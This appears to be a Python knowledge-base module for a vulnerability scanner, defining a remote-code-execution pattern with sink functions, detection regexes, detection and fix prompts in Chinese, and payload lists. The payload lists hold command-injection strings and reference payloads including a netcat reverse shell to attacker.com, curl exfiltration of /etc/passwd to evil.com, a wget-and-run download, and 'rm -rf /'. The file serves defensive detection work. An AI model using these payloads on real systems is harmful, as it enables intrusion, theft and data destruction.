"""RCE 远程命令执行知识库"""
from .base import VulnerabilityPattern

RCE = VulnerabilityPattern(
    vuln_type="Remote Code Execution",
    severity="Critical",
    cwe_id="CWE-94",
    description="攻击者能够注入并执行任意系统命令或代码，完全控制服务器。",

    sink_patterns={
        "os.system": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "os.popen": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "subprocess.call": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "subprocess.run": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "subprocess.Popen": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "subprocess.check_output": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "exec": {"arg_index": 0, "sink_type": "EVAL"},
        "eval": {"arg_index": 0, "sink_type": "EVAL"},
        "compile": {"arg_index": 0, "sink_type": "EVAL"},
        "__import__": {"arg_index": 0, "sink_type": "EVAL"},
        "Runtime.exec": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "ProcessBuilder": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "shell_exec": {"arg_index": 0, "sink_type": "OS_COMMAND"},
        "system": {"arg_index": 0, "sink_type": "OS_COMMAND"},
    },

    patterns=[
        r'os\.system\s*\(',
        r'os\.popen\s*\(',
        r'subprocess\.\w+\s*\(',
        r'eval\s*\(',
        r'exec\s*\(',
        r'shell_exec\s*\(',
        r'Runtime\.exec',
    ],

    detection_prompt="""分析以下代码是否存在 RCE 漏洞：

1. 用户输入是否直接传入命令执行函数 (os.system, subprocess, eval, exec等)
2. 是否使用了 shell=True 参数？
3. 输入过滤是否可绕过 (如管道符 |、分号 ;、反引号 `、$() 等)
4. 是否使用了 eval/exec 执行用户可控的代码字符串？
5. 是否对输入做了充分的校验和白名单过滤

如果确认存在 RCE：
- 说明执行上下文 (系统命令 / Python代码 / 表达式求值)
- 攻击向量示例 (如反弹shell、文件读取等)""",

    fix_prompt="""为以下 RCE 漏洞生成安全修复代码：

要求：
1. 用白名单替代黑名单
2. 使用 subprocess.run 并设置 shell=False，参数以列表传递
3. 避免使用 eval/exec，使用安全的替代方案 (如 ast.literal_eval)
4. 对输入做严格的类型校验
5. 给出完整的修复前后对比代码""",

    test_payloads=[
        "; whoami",
        "| cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "&& ls -la",
        "__import__('os').system('id')",
        "1; DROP TABLE users; --",
    ],

    reference_payloads=[
        "; nc -e /bin/bash attacker.com 4444",
        "| curl http://evil.com/$(cat /etc/passwd)",
        "&& wget http://evil.com/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh",
        "'; import os; os.system('rm -rf /')#'",
    ],

    references=[],
)
